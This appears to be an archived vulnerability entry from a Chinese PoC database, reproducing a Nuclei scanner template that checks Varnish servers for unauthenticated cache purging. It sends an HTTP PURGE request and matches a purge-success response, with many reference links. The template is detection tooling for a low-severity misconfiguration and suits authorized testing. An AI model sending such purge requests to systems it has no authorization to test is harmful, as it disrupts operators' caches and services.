---
title: 'unauthenticated-varnish-cache-purge: Varnish Unauthenticated Cache Purge'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Varnish
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauthenticated-varnish-cache-purge.yaml
biupoc_url: https://poc.biu.life/ti/oUa-dN6SR9DfUQ0F8v-hz85AHDE4rJC2ZSBgT2NKxEb0I_SGWplzbX_GcdfFOjAn5xbclXqdpNe-cahPWLtj7oASVTFH0SNzFZAuVA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauthenticated-varnish-cache-purge.yaml
- https://www.tenable.com/plugins/was/114946
- https://nvd.nist.gov/vuln/detail/CVE-2023-1920
- https://hackerone.com/reports/1911568
- https://hackerone.com/reports/2679440
- https://s4e.io/tools/varnish-unauthenticated-cache-purge-vulnerability-scanner
- https://medium.com/@cyb3rD1vvya/unauthenticated-cache-purging-vulnerability-1e77bad6ee18
- https://blogs.cappriciosec.com/application/103/Unauthenticated-Varnish-Cache-Purge-Vulnerability
- https://www.reddit.com/r/bugbounty/comments/1rpifm1/unauthenticated_cache_purge_marked_informative/
- https://sapt.medium.com/apple-hall-of-fame-for-a-small-misconfiguration-unauth-cache-purging-faf81b19419b
---

# unauthenticated-varnish-cache-purge: Varnish Unauthenticated Cache Purge

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oUa-dN6SR9DfUQ0F8v-hz85AHDE4rJC2ZSBgT2NKxEb0I_SGWplzbX_GcdfFOjAn5xbclXqdpNe-cahPWLtj7oASVTFH0SNzFZAuVA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Varnish
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

As per guideline one should protect purges with ACLs from unauthorized hosts.

## PoC

```yaml
id: unauthenticated-varnish-cache-purge

info:
  name: Varnish Unauthenticated Cache Purge
  author: 0xelkomy
  severity: low
  description: As per guideline one should protect purges with ACLs from unauthorized hosts.
  reference:
    - https://book.varnish-software.com/4.0/chapters/Cache_Invalidation.html
    - https://hackerone.com/reports/154278
  metadata:
    max-request: 1
  tags: misconfig,cache,hackerone,varnish,vuln

http:
  - method: PURGE
    path:
      - "{{BaseURL}}"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<title>200 Purged</title>'
          - '"status": "ok"'
        condition: or

      - type: status
        status:
          - 200
# digest: 490a0046304402202c385aa7bd9654ccf7f6100d4c3435a5a2a0e48bc16aab10e7695b97737a9fff0220722c2fdccef3442f161a2c883ebc18b63510d39b627db45c7d78258b4a759aa6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauthenticated-varnish-cache-purge-varnish-unauthenticated-cache-purge.yaml`](../../pocs/2025/2025_unauthenticated-varnish-cache-purge-varnish-unauthenticated-cache-purge.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauthenticated-varnish-cache-purge.yaml
- https://www.tenable.com/plugins/was/114946
- https://nvd.nist.gov/vuln/detail/CVE-2023-1920
- https://hackerone.com/reports/1911568
- https://hackerone.com/reports/2679440
- https://s4e.io/tools/varnish-unauthenticated-cache-purge-vulnerability-scanner
- https://medium.com/@cyb3rD1vvya/unauthenticated-cache-purging-vulnerability-1e77bad6ee18
- https://blogs.cappriciosec.com/application/103/Unauthenticated-Varnish-Cache-Purge-Vulnerability
- https://www.reddit.com/r/bugbounty/comments/1rpifm1/unauthenticated_cache_purge_marked_informative/
- https://sapt.medium.com/apple-hall-of-fame-for-a-small-misconfiguration-unauth-cache-purging-faf81b19419b
